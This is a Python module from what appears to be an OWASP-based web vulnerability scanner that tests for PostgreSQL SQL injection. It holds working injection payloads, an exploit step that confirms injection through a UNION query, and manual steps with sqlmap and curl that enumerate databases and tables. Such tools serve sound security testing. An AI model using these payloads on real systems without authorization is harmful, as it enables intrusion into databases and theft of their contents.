# modules/inpv/inpv_05_pgsql.py
"""
WSTG-INPV-05 (PostgreSQL): Testing for PostgreSQL Injection
OWASP Web Security Testing Guide v4.2
"""

from typing import List, Dict
from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError


class WSTG_INPV_05_PGSQL(BaseModule):
    """Test des injections SQL specifiques a PostgreSQL"""

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "SQL Injection - PostgreSQL"
        self.wstg_id = "WSTG-INPV-05-PGSQL"
        self.description = "Test for PostgreSQL-specific SQL injection vulnerabilities"
        self.payloads = load_payloads('sqli_postgres.txt') or [
            "' AND PG_SLEEP(0)--",
            "' UNION SELECT NULL--",
            "' UNION SELECT version(),NULL--",
            "' AND 1=CAST((SELECT version()) AS INT)--",
            "'; SELECT PG_SLEEP(3)--",
            "' UNION SELECT current_database(),current_user--",
        ]

    async def scan(self) -> List[Vulnerability]:
        self.logger.info(f"[INPV-05-PGSQL] Scan PostgreSQL SQLi sur {self.target}")
        try:
            entry_points = await self._find_entry_points()
            for point in entry_points:
                await self._test_point(point)
            return self.results
        except Exception as e:
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        confirmed = []
        for vuln in self.results:
            exploit_payload = "' UNION SELECT version(),NULL--"
            url = vuln.url + f"?{vuln.parameter}={exploit_payload}"
            try:
                response, status, _ = await self.http.get(url)
                if 'postgresql' in response.lower() or 'postgres' in response.lower():
                    vuln.confirmed = True
                    vuln.severity = Severity.CRITICAL
                    vuln.cvss = 9.0
                    vuln.evidence = "PostgreSQL version string detected in response"
                    vuln.manual_check = {
                        'commands': [
                            f"curl '{vuln.url}?{vuln.parameter}=' UNION SELECT version(),NULL--'",
                            f"sqlmap -u '{vuln.url}?{vuln.parameter}=1' --dbms=postgresql --dbs",
                        ],
                        'steps': [
                            "1. Tester: ' UNION SELECT version(),NULL--",
                            "2. Si version PostgreSQL apparait: injection confirmee",
                            "3. Enumerer les bases: ' UNION SELECT datname,NULL FROM pg_database--",
                            "4. Enumerer les tables: ' UNION SELECT table_name,NULL FROM information_schema.tables--",
                        ]
                    }
                    confirmed.append(vuln)
            except Exception:
                pass
        return confirmed

    async def _find_entry_points(self):
        from urllib.parse import urlparse, parse_qs
        points = []
        try:
            response, status, headers = await self.http.get(self.target)
            import re
            links = re.findall(r'href=["\']([^"\']*\?[^"\']+)["\']', response, re.IGNORECASE)
            for link in links[:10]:
                parsed = urlparse(link)
                params = parse_qs(parsed.query)
                for param in params:
                    points.append({'url': self.target + parsed.path, 'param': param, 'method': 'GET'})
        except Exception:
            pass
        if not points:
            points.append({'url': self.target, 'param': 'id', 'method': 'GET'})
        return points

    async def _test_point(self, point: Dict):
        url = point['url']
        param = point['param']
        for payload in self.payloads[:5]:
            try:
                test_url = f"{url}?{param}={payload}"
                response, status, headers = await self.http.get(test_url)
                if self._detect_pgsql_error(response):
                    vuln = Vulnerability(
                        id=f"{self.wstg_id}-{len(self.results)+1}",
                        name=f"PostgreSQL Injection in '{param}'",
                        description=f"Le parametre '{param}' est vulnerable a l'injection SQL PostgreSQL",
                        severity=Severity.CRITICAL,
                        cvss=9.0,
                        url=url,
                        parameter=param,
                        payload=payload,
                        evidence=response[:300],
                        solution="Utiliser des requetes preparees (parameterized queries)",
                        type='sqli_postgres',
                        references=["https://owasp.org/www-community/attacks/SQL_Injection"]
                    )
                    self.add_vulnerability(vuln)
                    break
            except Exception:
                pass

    def _detect_pgsql_error(self, response: str) -> bool:
        errors = [
            'postgresql', 'psql', 'pg_query', 'pg_exec',
            'unterminated quoted string', 'syntax error at or near',
            'ERROR: invalid input syntax', 'ERROR: operator does not exist',
            'pg_sleep', 'PG_SLEEP',
        ]
        resp_lower = response.lower()
        return any(e.lower() in resp_lower for e in errors)
